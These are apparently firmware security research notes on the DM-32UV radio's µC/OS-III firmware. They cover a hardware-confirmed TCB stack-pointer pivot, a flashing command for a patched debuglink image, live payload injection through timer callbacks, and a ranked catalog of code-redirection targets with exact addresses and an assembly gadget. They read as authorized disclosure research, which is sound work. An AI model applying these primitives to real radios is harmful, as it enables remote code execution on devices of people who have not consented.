(not FreeRTOS's `hostlink_task`); re-derive which callee-saved regs the owning µC/OS task needs intact.
TODO: confirm specific chains fire on the testbed/stock (the addresses are now the stock µC/OS ones).

<a id="doc-firmware-writeups-exploit-primitives-ucos-md--16-stack-pivot--re-modeled-for-µcos-freertos-gadget-is-gone"></a>
##### §1.6 Stack pivot — RE-MODELED for µC/OS (FreeRTOS gadget is gone)
- OLD (FreeRTOS): `PIVOT 0x10e38 (ld.w r14,(r4,0); br port_restore)` → `port_restore 0x10de8`. **Absent in µC/OS.**
- NEW (µC/OS, native): the only SP←memory path is the scheduler's `ld.w r14,(TCB,0)` (StkPtr load) in
  `OSCtxSw`/`OSIntCtxSw`/`OSStartHighRdy`, each followed by the shared 0x44-frame restore. So:
  **write-what-where (§1.2 bug#2) overwrites a target TCB's `StkPtr` (TCB+0) with a pointer to a POKEd
  fake frame; the next context switch to/through that TCB loads SP = fake frame and the restore idiom
  loads r0-r13, r15, PSR(cr2), PC(cr4) → `rte` → FULL register + PC + PSR control.** This is *stronger*
  than the FreeRTOS pivot (which the doc rated a crash-oracle): it reaches every GP register plus PSR, and
  the target (a TCB StkPtr at a fixed `.bss`/pinned address, e.g. cds TCB 0x3a298+0) is a clean, known
  write destination. **DONE 2026-12-03 — FIRED ON REAL HARDWARE (P6):** poked a fake frame in the dbg2-free
  gap, repointed a live TCB's StkPtr at it, and got **10/10 attacker-chosen GPRs + PC**, identical QEMU and
  hardware. **Caveat:** r4(+0x10)/r6(+0x18) must stay cloned (the restore trampoline derefs them). Also, on the
  live build the restore is **TWO-STAGE**: PC-control is at **StkPtr+0x40 AND +0x48** (app tasks resume
  0x03067ea6 @ +0x48, the clean reversible slot); **+0x34 is r13, NOT the PC**. Full writeup:
  `memory_corruption_primitives.md`. (Scripts: scratchpad/p6.py; sentinel method pinned +0x40/+0x48/+0x34.)

<a id="doc-firmware-writeups-exploit-primitives-ucos-md--17-info-leak--unchanged-not-needed-no-aslr"></a>
##### §1.7 Info leak — UNCHANGED (not needed; no ASLR)

<a id="doc-firmware-writeups-exploit-primitives-ucos-md--fidelity-ledger-µcos"></a>
#### Fidelity ledger (µC/OS)
- VERIFIED LIVE on the µC/OS testbed: the 0x44 context frame (r15@0x38/PSR@0x3C/PC@0x40), via a blocked
  task's saved frame; OS_TCB StkPtr@+0 / NamePtr@+0x34 (earlier); the reassembler struct @0x3bfd4 and the
  bug#2 OOB (RF-reachable, counter march observed); real µC/OS task stacks.
- RE-FOUND in the stock µC/OS image (2026-11-30): §1.5 ROP gadget set (r0-r3 marshals 134/50/64/31 + 9
  jsr-r3 call-gadgets; e.g. 0x03002132, 0x0302ae88) — addresses recorded, chains not yet fired on HW.
- **FIRED ON HW 1:1 (2026-12-03): §1.6 µC/OS TCB-StkPtr pivot** → 10/10 GPR + PC control (keep r4/r6 cloned);
  the frame is two-stage (PC @ +0x40 AND +0x48; +0x34 = r13). Also HW-proven: vector redirect (VBR[16]=0x10040,
  advance EPC before `rte`), tick-hook @0x423ec. Scheduler globals located: OSTCBCurPtr=0x42238,
  OSTCBHighRdyPtr=0x429e4 (self-healing). One QEMU↔HW discrepancy: OSTCBCurPtr corruption is HW-fatal,
  QEMU-clean. Live build c5e2572a; see memory_corruption_primitives.md + rtos_flow_redirection_targets.md.
- §1.3 CONFIRMED in the stock µC/OS binary (2026-11-30): defcb slots @0x3e16c/0x3e174 + drain @0x03032aa0
  (call-then-clear) = the testbed's model 1:1; FSOP vtables @0x18000834/0x18000ab8/0x18000a84 (58 indirect
  sites, 20 singletons). Drain's calling context + OS_TMR usage still to confirm.
- FLAG (still needs stock-binary RE): the defcb drain's caller (task vs inline); whether the stock enables
  OS_TMR (OSTmr_Task + CallbackPtr@+0x8 call).
- UNCHANGED from EXPLOIT_PRIMITIVES.md: all platform facts, §1.1/§1.2/§1.4 mechanisms, the kill chain.


---

<a id="doc-firmware-writeups-flashing-vs-live-injection-md"></a>
## Firmware/writeups/FLASHING_VS_LIVE_INJECTION.md

<a id="doc-firmware-writeups-flashing-vs-live-injection-md--dm-32uv--how-the-app-was-flashed-vs-the-live-injection-technique"></a>
### DM-32UV — how the app was flashed, vs. the live-injection technique

Authorized coordinated-disclosure research on the owner's own DM-32UV. Two different ways to get our code
running on the radio. **Technique A** (what put the debuglink on the radio) writes flash and persists.
**Technique B** (how we now test exploit payloads) writes only RAM and vanishes on reboot.

---

<a id="doc-firmware-writeups-flashing-vs-live-injection-md--technique-a--persistent-flash-of-the-patched-app-region-how-the-debuglink-got-there"></a>
#### Technique A — persistent flash of the patched app region (how the debuglink got there)

**Goal:** permanently replace the app region with the patched image so the debuglink is present every boot.
**Tool:** the local `rfoundry` flasher (see skill `dm32-flashing`) — **never** stubtool/flash_self/reflash.

<a id="doc-firmware-writeups-flashing-vs-live-injection-md--the-image"></a>
##### The image
- Produced by `patch_dm32_032_debuglink.py` (blob @ flash `0xe1080` + bsr retarget @ flash `0xc0a26`).
- Must be the **app region only**: flash `0x0c000..0x0e8000` (`0xdc000` B). It must **exclude**:
  - bootloader `0x00000..0x0bfff` (recovery — never written),
  - per-unit sector `0xb000` (per-radio hwbind — never anyone else's),
  - AMBE codec slot `0x0e8000..0x100000` (handled via `--codec`).

<a id="doc-firmware-writeups-flashing-vs-live-injection-md--the-command-that-worked-bootloader--update-mode-route"></a>
##### The command that worked (bootloader / update-mode route)
```
cd /path/to/dm32_mi_research/open25/build/upstream/tools/rfoundry
python3 -m rfoundry flash /path/to/dm32_mi_research/m7ocm_mods/real_patched_032_app.bin \
    --board dm32 --route bootloader --codec merge \
    --stock /path/to/dm32_mi_research/emu/fw/GD25080ETIG.BIN \
    --port /dev/cu.usbserial-83420 --wait 120 --yes
```
Run `--dry-run` first (prints the exact sectors erased/written, touches nothing); drop it once the plan looks right.

<a id="doc-firmware-writeups-flashing-vs-live-injection-md--what-each-flag-did--why"></a>
##### What each flag did / why
- `--route bootloader` — stock radio, so the **Baofeng update mode** (not the stub route). Update mode =
  **hold PTT + SK1 while powering on**: green LED, dark screen, a persistent serial loader.
- `--codec merge --stock GD25080ETIG.BIN` — our app image has no codec; `merge` writes the codec from the
  stock file. (`--codec keep` failed here — the codec can't be kept when the image doesn't carry it.)
- `--stock` also supplies the **bootloader key** (derived from the stock image).
- `rfoundry` diffs sectors and writes only what changed, leaves the bootloader + per-unit sector intact,
  and verifies after restart.

<a id="doc-firmware-writeups-flashing-vs-live-injection-md--the-snags-we-hit-and-fixes"></a>
##### The snags we hit (and fixes)
1. `image ends past flash` — I'd given the full 1 MB. **Fix:** app region only.
2. `reaches into codec sector(s)` — app region ran into `0x0e8000+`. **Fix:** trim to `…0x0e8000`.
3. `codec can't be kept` with `--codec keep`. **Fix:** `--codec merge` + `--stock`.
4. **Update-mode timing race** — `--wait` expired before the radio was in update mode (`radio answered 00,
   expected 06`). **Fix:** bring the radio up in **update mode first** (it's a persistent loader — it waits),
   *then* run the flash. This is the step that needs the operator's hands.

<a id="doc-firmware-writeups-flashing-vs-live-injection-md--properties"></a>
##### Properties
- **Persistent** (survives reboot), **writes flash**, needs the operator (power-cycle + key combo),
  slower, and is the only way to change code that must be present at every boot (like the debuglink itself).
- Recovery: a bad flash is fixed by re-flashing `restore_stock_032_app.bin` the same way; the untouched
  bootloader always brings the radio back into update mode. (Privacy note: `rfoundry` by default reports the
  radio model/build/result to the RadioFoundry project — add **`--no-reporting`** to suppress that.)

---

<a id="doc-firmware-writeups-flashing-vs-live-injection-md--technique-b--live-code-injection-over-the-debuglink-how-we-test-exploit-payloads"></a>
#### Technique B — live code injection over the debuglink (how we test exploit payloads)

**Goal:** run a payload (shellcode / an *OP chain) on the radio *right now*, observe it, and undo it —
without flashing anything. This is only possible **because** Technique A already put the debuglink on the radio.

<a id="doc-firmware-writeups-flashing-vs-live-injection-md--mechanism"></a>
##### Mechanism
The debuglink (`live.py`, UART0 = `/dev/cu.usbserial-83420`) gives **peek / poke** of any address in the
running firmware. To execute a payload:
1. **`poke`** the payload bytes into a free/benign RAM or flash-shadow region (e.g. the free area by the blob,
   or scratch RAM) — no overwrite of live code needed.
2. **Trigger** it by `poke`-ing a **function pointer the RTOS will call** — the cleanest is a self-triggering
   `OS_TMR.CallbackPtr` (`0x3e140+0x08` fires every 10 ticks; `0x3ebb0+0x08` every 6). On the next tick the
   timer task calls our payload. (This *is* the FSOP primitive, exercised deliberately with the oracle.)
3. **Observe** with `peek` (PC residency, a result byte the payload writes, the LED, a register).
4. **Restore** by `poke`-ing the original callback pointer back.

<a id="doc-firmware-writeups-flashing-vs-live-injection-md--properties-1"></a>
##### Properties
- **Non-persistent** — a power cycle wipes RAM and the radio is back to the clean flashed image. A buggy
  payload at worst needs a reboot; **flash, bootloader and per-unit sector are never touched.**
- **No operator keys / no power-cycle** to apply — it's all over the cable.
- **Observable** — the debuglink is a live memory oracle, so we see the payload work (the whole point of
  putting it on the radio).
- This is also exactly the **pivot target** for the real-bug work: bug#1 (APRS `addAprsRecord` overflow) or
  bug#2 (DMR reassembler WWW) lands PC/control the same way the poke does, so a payload proven via Technique B
  is the thing the RF bug pivots *into*.

<a id="doc-firmware-writeups-flashing-vs-live-injection-md--the-one-caution"></a>
##### The one caution
Pointing a live timer callback at injected code runs it in the timer-task context — the payload must
preserve registers and return cleanly (`rts`) or the task faults (→ reboot, reversible). Benign payloads
(LED morse, pure DOP register writes) are the safe first tests; anything that keys the transmitter
(RX→TX pivot) is RF emission and stays gated on the dummy load + operator, regardless of technique.

---

<a id="doc-firmware-writeups-flashing-vs-live-injection-md--one-line-contrast"></a>
#### One-line contrast

| | A: flash (rfoundry) | B: live injection (debuglink) |
|---|---|---|
| Writes | **flash** (app region) | **RAM** only |
| Persists reboot | yes | no |
| Needs operator keys/power-cycle | yes | no |
| Reversible | re-flash restore image | power cycle |
| Use | install the debuglink itself | test/trigger exploit payloads |
| Risk to recovery | none (bootloader/per-unit untouched) | none (no flash write at all) |


---

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md"></a>
## Firmware/writeups/control_flow_redirection_target_catalog.md

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--control-flow-redirection-target-catalog--dm-32uv-032-c-sky-ck803s-µcos-iii"></a>
### Control-flow-redirection target catalog — DM-32UV (.032, C-SKY CK803S, µC/OS-III)

Authorized research on the owner's own radio (Radio A). This is the **target-centric** companion to
`memory_corruption_primitives.md` (primitive-centric: what you can *do*) and `rtos_flow_redirection_targets.md`
(the RTOS-object list). This file answers the question **"given a write-what-where, WHERE do I write to steer
the program counter, and WHY does each location work?"** — every candidate, ranked, with an ASCII picture of the
exact mechanism that turns a written word into `PC`.

Platform facts that make all of this possible (confirmed, no caveats):
- **No MPU/NX in this configuration.** IRAM is **read-write-execute**; the CPU runs **supervisor** with IE+EE
  set (PSR `0x80000140`). A data word you write can be executed; a code pointer you plant will be called.
- **No ASLR / no stack canary.** Every address below is fixed per build; no info-leak step is needed.
- **Flash (XIP `0x0300c000+`) is read-only to the CPU** — stores are silent no-ops. You cannot patch code;
  you redirect *pointers that code reads*, or you execute *data you place in RWX RAM*.
- All of IRAM `0x10000..0x58000` and SRAM2 `0x18000000..0x18008000` is writable by the debuglink and by the two
  firmware write-what-where bugs (§8).

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--0-how-to-read-this-file--the-two-address-sets-and-the-validation-legend"></a>
#### 0. How to read this file — the two address sets and the validation legend

Addresses here come from **two builds** and you must not mix them blindly:

| set | build | how obtained | trust |
|-----|-------|--------------|-------|
| **LIVE (c5e2572a)** | the dbg2 debuglink image on Radio A | fired + 1:1 QEMU/HW this session | use directly |
| **SURVEY (.032)** | earlier peek-only / stock-binary RE | located, not all re-fired on c5e2572a | **re-scan before use** |

The OS-object region **shifted between builds** (`0x3fxxx` TCB nodes in the SURVEY set → `0x42xxx` on LIVE). So
any `0x3xxxx` SURVEY address (dispatch table `0x39058`, defcb `0x3e16c`, TCB nodes `0x3fb00`...) is a *candidate
offset*, not a live address — re-run the scan (`scratchpad/stockdbg/live.py`) on c5e2572a first. SRAM
(`0x18xxxxxx`) objects are more stable but still verify.

```
  LEGEND (validation status, used on every target below)
  ✅HW   fired AND 1:1-validated on Radio A (c5e2572a), identical to QEMU
  ◐HW    located & mechanism proven on c5e2572a, but NOT a durable single write (needs a window / extra step)
  ⚠DIV   QEMU<->HW DISCREPANCY: works/clean in QEMU but FAULTS on hardware — HW is the only oracle
  ○SURV  surveyed on an earlier build; address likely version-shifted → re-scan on c5e2572a before use
```

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--1-the-core-mechanism--three-ways-a-written-word-reaches-pc"></a>
#### 1. The core mechanism — three ways a written word reaches `PC`

Everything in this catalog is one of exactly **three transfer mechanisms**. Know these three pictures and every
target below is just "which pointer, how often, in what context."

```
  MECHANISM A — SCHEDULER RESTORE (a saved task frame / a TCB / a scheduler global)
  ----------------------------------------------------------------------------------
  trigger: the next context switch into the victim task (it unblocks, or a higher-prio task yields)

     OSSched / OSCtxSw                                   your written word travels:
          |  ld.w r14,(OSTCBHighRdyPtr) ; r14 = next TCB        [T9: HighRdy]  --\
          |  ld.w sp ,(r14,0)           ; sp  = TCB.StkPtr      [T4: TCB.StkPtr]--+--> picks the FRAME
          |  ldm  r2-r13,(sp)           ; +0x08..+0x34 -> regs  [regs: garbage, not PC]
          |  ld.w r15,(sp,0x40)         ; stage-1 PC            [T3: +0x40] -------\
          v  rts/br  -> trampoline @0x10988                                        >-- becomes PC
             trampoline: rte  (epsr=sp+0x44, epc=sp+0x48)       [T2: +0x48] -------/
                  |
                  v
             TASK RESUMES at  ===[ PC ]===   (fetch of your value)

  MECHANISM B — PERIODIC / EVENT INDIRECT CALL (a function pointer the kernel or a table dereferences)
  ----------------------------------------------------------------------------------
  trigger: a clock tick (~1 ms), an event post, an indexed dispatch — the firmware ITSELF calls your ptr

     every tick / on event:  fn = *PTR ; jsr fn           [T6 hook / T13 table / T15 vtable / T16 defcb]
                                   |                              |
                                   v                              v
                              YOUR PTR  ===[ PC ]===        (no task corruption; runs in caller's context)

  MECHANISM C — EXCEPTION / INTERRUPT VECTOR (the CPU dereferences VBR on trap/IRQ)
  ----------------------------------------------------------------------------------
  trigger: the next exception/IRQ of that vector number (or you fire one with `trap`)

     exception/IRQ #n  --> CPU loads  handler = *(VBR + 4*n) ; PC = handler   [T5: vector table]
                                   |
                                   v
                              YOUR HANDLER  ===[ PC ]===   (exception context; EPC = faulting addr)
```

**Why this matters for target selection:** Mechanism A is *task-context* and can be made **reversible &
self-healing** (the cleanest). Mechanism B is *recurring and automatic* (best for persistence / "fires on its
own"). Mechanism C is *earliest and most privileged* but collides with dbg2's own fault capture. A target's rank
is mostly a function of (i) which mechanism, (ii) how often it triggers, (iii) whether one write is durable,
(iv) reversibility, and (v) HW-validation status.

--------------------------------------------------------------------------------------------------------------
<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--2-the-ranked-target-catalog"></a>
#### 2. The ranked target catalog

> Baseline for comparison — **T0 CMD_CALL (`dbg2` command `0x17`)**. Not a corruption target: it is the
> debuglink *telling* the CPU to `jsr target` on a scratch stack and return `r0`. It is the **cleanest RCE**
> (no task touched, fully repeatable) and the yardstick every corruption target is measured against. Use it to
> *stage and test* payloads; use the targets below when the goal is to fire from a firmware bug with no
> debuglink, or to study how corruption propagates. ✅HW.

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t1--task-saved-resume-pc--stkptr0x48---hw----best-single-word-redirect"></a>
##### T1 — Task saved resume PC @ `StkPtr+0x48`   ✅HW   ★ BEST single-word redirect
- **WHERE:** the blocked task's stack, `StkPtr + 0x48` (re-read `StkPtr` live under halt before writing).
- **WHAT:** the stage-2 `rte` EPC — the address the task *actually* resumes at. App tasks: `0x03067ea6`
  (uniform). Kernel tasks have their own value (Tick `0x00012832`, Stat `0x00013d58`).
- **WHY it's the best:** one word = PC, in the task's own context with all its real registers intact, and it is
  **reversible & self-healing** — chain back to the original PC and the task rebuilds a clean frame next time it
  blocks. Lowest blast radius of any corruption target. Mechanism A.
- **HOW (the reversible chain-back gadget, 38 B, runs AS the task then returns to stock):**
```
   StkPtr+0x48 = &gadget   (instead of 0x03067ea6)
        |
        v  (task resumes -> jumps to gadget, r0..r14 = the task's real regs, SP already popped)
   gadget: subi r14,-4 ; st.w r0,(r14)         ; borrow 1 scratch GPR on the task's own stack
           movih r15,0x1800; ori r15,,0x7b00   ; r15 = your payload sink
           movih r0,0xD00D ; ori r0,,0xF00D    ; <-- your payload (marker shown)
           st.w  r0,(r15,0)
           ld.w  r0,(r14) ; addi r14,4         ; restore scratch + SP (register-transparent)
           movih r15,0x0306; ori r15,,0x7ea6   ; r15 = 0x03067ea6 (original resume PC)
           rts                                 ; == stock resume: byte-identical hand-back
        |
        v
   task continues exactly as if nothing happened  -> frame self-heals on next block
```
- **TRIGGER:** next time that task is scheduled (keys/menu/Led tasks: on the next keypress / tick).
- **CAVEAT:** write it under `halt` so the overwrite is atomic vs the running restore.

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t2--task-saved-stage-1-pc--stkptr0x40---hw"></a>
##### T2 — Task saved stage-1 PC @ `StkPtr+0x40`   ✅HW
- **WHERE:** `StkPtr + 0x40`. **WHAT:** the stage-1 resume address (`0x00010988` = the restore trampoline).
- **WHY:** also a direct PC slot (proven by sentinel→EPC on QEMU and HW). Slightly *earlier* than +0x48 (it
  runs before the `rte`), so a gadget here executes with the trampoline's state, not the fully-restored task
  state. Prefer +0x48 for clean in-task execution; use +0x40 if you want to pre-empt the `rte`. Mechanism A.
- **PICTURE:** see §1 Mechanism A — +0x40 is loaded into `r15` and branched to *before* the trampoline's `rte`.

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t3--the-trap-stkptr0x34-is-r13-not-the-pc---hw-documented-non-target"></a>
##### T3 — "the trap": `StkPtr+0x34` is **r13, NOT the PC**   ✅HW (documented non-target)
- Kept here precisely because it *looks* like a target. The frame holds **two** flash-code-looking words,
  `0x0306c12c` @ +0x34 and `0x03067ea6` @ +0x48. A static read picks the wrong one. Writing +0x34 only corrupts
  r13; the task resumes and crashes *later* when r13 is used as a pointer — a silent wedge, no clean fault.
  **This sank the original PoC.** Method to avoid it: even-unmapped-sentinel → read captured fault EPC (§ below).
```
   +0x34  r13 = 0x0306c12c  ──write gadget here──►  r13 = &gadget (garbage pointer)
                                                     task resumes at the REAL +0x48 PC, runs on,
                                                     later: `ld.w rX,(r13,..)` -> fault FAR from your write
```

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t4--os_tcbstkptr--tcb0x00----fake-frame---hw----strongest-full-register-control"></a>
##### T4 — `OS_TCB.StkPtr` @ `TCB+0x00`  →  fake frame   ✅HW   ★ STRONGEST (full register control)
- **WHERE:** the first word of a target TCB (LIVE TCBs: idle `0x4284c`, Tick `0x42250`, Timer `0x42324`,
  Stat `0x42918`, ISR-Queue `0x4277c`, InputAlter `0x3eaa0`; re-read live).
- **WHAT:** the saved stack pointer. Repoint it at a **fake 0x4c-byte frame** you POKE into free RAM
  (gap `0x56540`, or `0x50000..0x58000`).
- **WHY:** the next switch *into* that task loads your entire frame — **r2..r13 + PSR + both PC stages** — so you
  control not just PC but the full register file (10/10 GPRs attacker-chosen in the HW test). Strongest
  corruption primitive; turns a single pointer write into a complete CPU-state pivot. Mechanism A.
- **HOW:**
```
     TCB+0x00 (StkPtr) ──redirect──►  FAKE FRAME @ 0x56540 (you built it)
                                      +0x08..+0x34  r2..r13  = your values  (EXCEPT keep r4/r6 cloned*)
                                      +0x3c,+0x44   PSR/EPSR = 0x80000140
                                      +0x48         PC       = &your_gadget
          next OSCtxSw into this task:  sp = StkPtr = 0x56540 ; ldm r2-r13 ; ... ; rte -> PC = your_gadget
          result: full register control + PC
   * r4(+0x10) and r6(+0x18) are dereferenced by the restore trampoline — leave them cloned from a real
     frame or the restore faults instead of handing you control. Clone a real frame as the template.
```
- **TRIGGER:** that task's next schedule. **REVERSIBILITY:** restore the original StkPtr (or let it be — the
  fake frame is one-shot); zero the gap afterward.
- **OS_TCB field layout (HW-CONFIRMED on c5e2572a, 2026-12-03 — needed to clone a TCB without clobbering it):**
```
   TCB+0x00  StkPtr        (RAM, the saved SP)                 <-- T4/T8/T9 write here
   TCB+0x08  StkLimitPtr   (RAM, stack top guard)
   TCB+0x20  NamePtr       (-> flash ASCII task name)          use to identify the task
   TCB+0x24  StkBasePtr    (RAM, stack bottom)
   TCB+0x28  EntryPtr      (-> flash task entry fn)            used on task (re)start
   TCB+0x37  Prio (byte)   (within the +0x34 word)
   TCB+0x38  StkSize       (small int, words)
   (verified by dumping the 'keys' TCB @0x38bb0: +0x20->"keys", +0x37=0x07=prio7, +0x28=0x03012ce0=entry.)
   NOTE: the repo's OLD README claimed NamePtr@+0x34 / StkBase@+0x38 / Entry@+0x3c — those are WRONG (off by
   0x14); poc.py's 0x20/0x24/0x38 are right. When you build a fake TCB, clone the real one and keep NamePtr,
   StkBasePtr and EntryPtr intact so any kernel code that reads them (and, per T8, StkPtr) stays valid.
```

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t5--exceptioninterrupt-vector-table--vbr-0x10000-esp-vbr160x10040---hw"></a>
##### T5 — Exception/interrupt vector table @ VBR `0x10000` (esp. `VBR[16]`=`0x10040`)   ✅HW
- **WHERE:** `0x10000..0x1007c`, 32 × u32 handler pointers, in **writable IRAM**. Live: vec0=`0x0300c000`
  (reset), vec7=`0x0300c08c` (dbg2 left it), vec1-6/8-31=`0x030e1160` (dbg2's fault entry — it owns these now).
- **WHAT:** the CPU's dispatch table. Overwrite entry *n*; the next exception/IRQ #n jumps to your handler.
- **WHY:** earliest, most-privileged redirect — runs in exception context before the OS sees anything. You can
  even *fire it on demand* with `trap`. Mechanism C.
- **HOW (fire it yourself with `trap 0` → vector 16):**
```
   VBR[16] @ 0x10040  ──write──►  &your_handler (staged in the gap)
        |
   CALL a stub that executes  `trap 0`
        |
        v   CPU: EPC = addr of the trap insn ; PC = *(VBR+4*16) = your_handler
   your_handler: ... do work ...  (marker 0xBEEF0001 -> 0x18007b20)
        >>> MUST advance EPC first:  mfcr r2,epc ; addi r2,4 ; mtcr r2,epc <<<
        rte
   WITHOUT the EPC advance: `trap` set EPC to the trap itself, so `rte` re-executes `trap` FOREVER
   (infinite loop, dead link). This wedged the first attempt. With it: 1:1 QEMU/HW.
```
- **CAVEAT:** dbg2 owns vec1-6/8-31 for fault capture, so an *independent* redirect collides with it; use a
  vector dbg2 left (0, 7) or save/restore the entry around your use.

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t6--os_apptimetickhookptr--0x423ec---hw----best-recurring--fires-on-its-own"></a>
##### T6 — `OS_AppTimeTickHookPtr` @ `0x423ec`   ✅HW   ★ best RECURRING / "fires on its own"
- **WHERE:** `0x423ec` (LIVE). **WHAT:** a live code pointer (`0x030e112e` = dbg2's own tick tramp — dbg2
  hijacks exactly this slot, which proves the mechanism).
- **WHY:** the kernel calls `*0x423ec` **every OS tick (~1 ms)** in tick-ISR context. Highest-frequency,
  fully-automatic app-level redirect — write once, it fires ~1000×/s with no further action. Mechanism B.
- **HOW:**
```
   OS tick ISR (every ~1ms):  fn = *0x423ec ; jsr fn
        0x423ec ──write──► &your_code      ==>  your_code runs every tick, ISR context
```
- **CAVEAT:** currently dbg2-owned; to use independently, save the value and restore it after, or chain to it.

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t7--null-µcos-app-hooks-tasksw--idle--stat--create--del--return---surv"></a>
##### T7 — NULL µC/OS app hooks (TaskSw / Idle / Stat / Create / Del / Return)   ○SURV
- **WHERE:** sibling BSS slots near `0x423ec` (exact LIVE addresses not all pinned — need an
  `OSTaskSwHook`/`OS_IdleTask` literal-pool disasm on c5e2572a). **WHAT:** app hook pointers that are **NULL in
  stock** → the kernel skips them; write a code pointer and the kernel *starts* calling it.
- **WHY:** like T6 but at different cadences (TaskSw = every context switch, Idle = whenever idle runs, Stat =
  stat task). Multiple independent "fires on its own" slots, and unlike T6 they aren't dbg2-owned. Mechanism B.
- **STATUS:** mechanism is identical to T6 (proven); addresses are the follow-up.

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t8--ostcbcurptr--0x42238---div---conditionally-fatal--stkptr-validity-dependent-the-one-qemuhw-gap"></a>
##### T8 — `OSTCBCurPtr` @ `0x42238`   ⚠DIV   (conditionally fatal — StkPtr-validity dependent; the one QEMU↔HW gap)
- **WHERE:** `0x42238` (LIVE). **WHAT:** the "currently-running TCB" pointer; `OSCtxSw` saves the outgoing
  context to `*OSTCBCurPtr` (i.e. `*(CurPtr+0) = outgoing SP`).
- **WHAT A/B TESTING SHOWED (chased 2026-12-03):** CurPtr corruption is **NOT fatal per se** — the outcome
  depends entirely on whether the fake TCB's **StkPtr** is valid, because **hardware dereferences
  `OSTCBCurPtr->StkPtr` during the halt/resume window and QEMU does not**:
  - fake TCB with a **VALID (cloned) StkPtr → 1:1 CLEAN on QEMU *and* hardware** (CurPtr reverts to idle
    `0x4284c`, radio healthy). [P9c]
  - fake TCB with an **INVALID (sentinel) StkPtr → QEMU tolerates it, HARDWARE faults** (vec6/trace, EPC
    `0x0306c12c`=OSTimeGet, prio-0 ISR Queue Task), freezing the radio (RESET to recover). [P9b]
- **HOW / why it diverges:**
```
   0x42238 (OSTCBCurPtr) ──write──► &FAKE_TCB
        the HW halt lands in the prio-0 ISR QUEUE task; its resume path does  ld.w rX,(*CurPtr->StkPtr)
                              |                                          |
              FAKE_TCB.StkPtr = VALID (cloned) ──────────────► deref OK ──┴─► CurPtr reverts, healthy (QEMU==HW)
              FAKE_TCB.StkPtr = sentinel (unmapped) ─────────► deref FAULTS on HW only (vec6/trace @OSTimeGet)
        QEMU halt lands in IDLE; it never derefs *CurPtr->StkPtr before the scheduler reverts CurPtr -> so
        QEMU "tolerates" even the sentinel and never shows the landmine.
   RULE: if you corrupt a scheduler TCB pointer, make the fake TCB's StkPtr VALID. A sentinel StkPtr is an
   HW-ONLY fault the emulator will not reproduce. (Confirmed by the P9b-vs-P9c A/B: scratchpad/p9c.py.)
```
- **USE:** with a VALID-StkPtr fake TCB this is a clean, reversible scheduler-pointer write (though CurPtr
  self-reverts, so it is not by itself a durable redirect — pair with T10). Its main value now is the
  harness-fidelity lesson it taught. Mechanism A.

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t9--ostcbhighrdyptr--0x429e4---hw---self-healing--needs-a-window-or-the-ready-list"></a>
##### T9 — `OSTCBHighRdyPtr` @ `0x429e4`   ◐HW   (self-healing — needs a window or the ready-list)
- **WHERE:** `0x429e4` (LIVE — located as the paired literal to CurPtr in the OSCtxSw/OSSched pools). **WHAT:**
  the "next TCB to run" pointer; `OSCtxSw` loads SP from `*HighRdyPtr+0`.
- **WHY it's only ◐:** a single write *is* honored by the very next switch, BUT `OSSched` **recomputes
  HighRdyPtr from the ready list every time it runs** — so your value is overwritten (reverts to idle
  `0x4284c`) almost immediately. Proven identical QEMU/HW. Not a durable one-shot. Mechanism A.
- **HOW / how to actually exploit it:**
```
   0x429e4 (HighRdyPtr) ──write──► &FAKE_TCB
        next OSCtxSw:  sp = FAKE_TCB.StkPtr -> restore -> PC  (your redirect fires IF you win the window)
        but next OSSched:  HighRdyPtr = recompute_from(OSRdyList, OSPrioTbl)  -> your value GONE
   EXPLOIT PATHS:
     (a) win the race: write HighRdyPtr in the narrow window just before a forced switch (halt + arm + resume).
     (b) DURABLE instead: corrupt the INPUTS the scheduler recomputes FROM  ->  T10.
```

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t10--osrdylist--ospriotbl-ready-list-inputs---surv---the-durable-scheduler-redirect"></a>
##### T10 — `OSRdyList[]` / `OSPrioTbl` (ready-list inputs)   ○SURV   (the durable scheduler redirect)
- **WHERE:** the ready-list / priority-table region near the scheduler globals (candidate TCB-pointing words in
  SURVEY: `0x42310 0x42748 0x4274c 0x42838 0x40b98 0x429d4 0x41b00 0x41b30 0x42908 0x429d8 0x41de0 0x4230c
  0x423e4 0x4290c` — re-scan on c5e2572a). **WHAT:** the data `OSSched` derives `OSTCBHighRdyPtr` *from*.
- **WHY:** corrupting these is the **durable** version of T9 — because the scheduler *recomputes HighRdy from
  them*, a ready-list entry pointing at your fake TCB is re-selected every schedule instead of being wiped.
  Mechanism A (via the scheduler's own recompute). This is the right lever if you want a persistent scheduler
  hijack rather than a one-window shot.
- **STATUS:** addresses are SURVEY/candidate; locate the real `OSRdyList`/`OSPrioTbl` on c5e2572a before use.

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t11--pend-list-waiting-tcb-pointers-os_q--os_sem--os_flag---surv"></a>
##### T11 — Pend-list waiting-TCB pointers (OS_Q / OS_SEM / OS_FLAG)   ○SURV
- **WHERE:** the pend lists of the live sync objects (SURVEY: 20 SEM, 2 FLAG, 1 QUEUE). **WHAT:** the pointer to
  the TCB waiting on that object. **WHY:** on `post`/`signal`, the kernel takes the waiting TCB off the pend list
  and makes it ready — if you've repointed that waiter at a **fake TCB** (→ T4 fake frame), the post *schedules
  your frame*. Mechanism A, triggered by a specific firmware event (a feature posting a semaphore). Event-driven
  and stealthy (fires only on the real event). Re-scan the live object addresses on c5e2572a.

<a id="doc-firmware-writeups-control-flow-redirection-target-catalog-md--t12--os_tmrcallbackptr--os_tmr0x8-software-timer-callbacks---surv"></a>
##### T12 — `OS_TMR.CallbackPtr` @ `OS_TMR+0x8` (software-timer callbacks)   ○SURV
